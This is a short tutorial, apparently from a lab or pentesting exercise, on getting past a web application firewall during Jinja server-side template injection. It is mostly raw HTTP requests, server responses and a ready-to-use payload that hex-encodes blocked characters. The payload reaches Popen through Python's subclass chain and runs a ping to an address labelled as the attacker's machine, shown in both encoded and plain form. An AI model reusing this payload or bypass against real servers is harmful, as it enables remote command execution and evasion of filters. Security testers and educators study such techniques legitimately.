<h1>SSTI WAF Bypasses - FOR EDUCATIONAL PURPOSES ONLY</h1>

Sometimes when testing or exploiting SSTI you have to bypass a WAF, other type of filter that blocks certain characters or strings.

<h1>Using Hex Values</h1>

Scenario: Web Application using Jinja Framework

We can use Hex values to bypass character restrictions. '.' and '_' are blocked by the application

We can attempt to use Hex values to bypass the restrictions on the **.** and **_** characters

[SSTI VERIFICATION]

**MY REQUEST**

```
GET /{{69*69}} HTTP/1.1
Host: 10.146.166.160:8080
Cookie: session=redacted
```

**SERVER RESPONSE**

```No results for <b> 4761 </b>```


[IDENTIFYING BLOCKED CHARACTERS]

**MY REQUEST**

```
GET /{{.}} HTTP/1.1
Host: 10.146.166.160:8080
Cookie: session=redacted
```

**SERVER RESPONSE**

```403 INVALID CHARACTERS DETECTED Your request has been blocked```

**MY REQUEST**

```
GET /{{_}} HTTP/1.1
Host: 10.146.166.160:8080
Cookie: session=redacted
```

**SERVER RESPONSE**

```403 INVALID CHARACTERS DETECTED Your request has been blocked```


<h2>The Bypass</h2>

_ -> \x5f

. -> \x2e

```
GET /{{((request|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|last|attr('\x5f\x5fsubclasses\x5f\x5f')()|selectattr('\x5f\x5fname\x5f\x5f','equalto','Popen')|first)('ping${IFS}-c${IFS}5${IFS}192\x2e168\x2e134\x2e173',shell=True,stdout=-1))|attr('communicate')()}} HTTP/1.1
Host: 10.146.166.160:8080
Cookie: session=redacted
```

**THE PAYLOAD**

{{((request|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|last|attr('\x5f\x5fsubclasses\x5f\x5f')()|selectattr('\x5f\x5fname\x5f\x5f','equalto','Popen')|first)('ping${IFS}-c${IFS}5${IFS}192\x2e168\x2e134\x2e173',shell=True,stdout=-1))|attr('communicate')()}}

**Unencoded**

{{((request|attr('__class__')|attr('__mro__')|last|attr('__subclasses__')()|selectattr('__name__','equalto','Popen')|first)('ping${IFS}-c${IFS}5${IFS}192.168.134.173',shell=True,stdout=-1))|attr('communicate')()}}

**WE ARE TRYING TO RUN 'ping -c 5 MY_ATTACKER_MACHINE_IP' TO VERIFY COMMAND EXECUTION**

Our payload is essentially doing:

```
request
  → __class__
  → __mro__
  → object
  → __subclasses__()
  → find Popen
  → execute command
```

```request|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')``` Is another way of writing ```request.__class__.__mro__```


